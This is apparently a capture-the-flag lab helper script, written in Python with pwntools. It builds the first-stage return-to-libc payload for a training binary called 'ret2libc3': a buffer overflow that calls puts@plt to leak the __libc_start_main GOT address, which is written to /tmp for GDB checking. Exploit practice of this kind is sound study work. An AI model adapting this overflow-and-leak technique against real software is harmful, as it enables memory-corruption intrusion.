#!/usr/bin/env python3
"""生成 ret2libc3 的 GDB 验证输入。"""

from pathlib import Path

from pwn import ELF, context, p32

CASE_DIR = Path(__file__).resolve().parent.parent
TARGET = CASE_DIR / "target" / "ret2libc3"

context.arch = "i386"
elf = ELF(str(TARGET), checksec=False)

with open("/tmp/ret2libc3_in.txt", "wb") as f:
    f.write(b"hello\n")

payload1 = (
    b"A" * 0x70
    + p32(elf.plt["puts"])
    + p32(elf.symbols["_start"])
    + p32(elf.got["__libc_start_main"])
)
with open("/tmp/ret2libc3_payload1.bin", "wb") as f:
    f.write(payload1 + b"\n")

print(f"payload1: {len(payload1)} bytes")
print(f"puts@plt={elf.plt['puts']:#x}, _start={elf.symbols['_start']:#x}, "
      f"GOT={elf.got['__libc_start_main']:#x}")
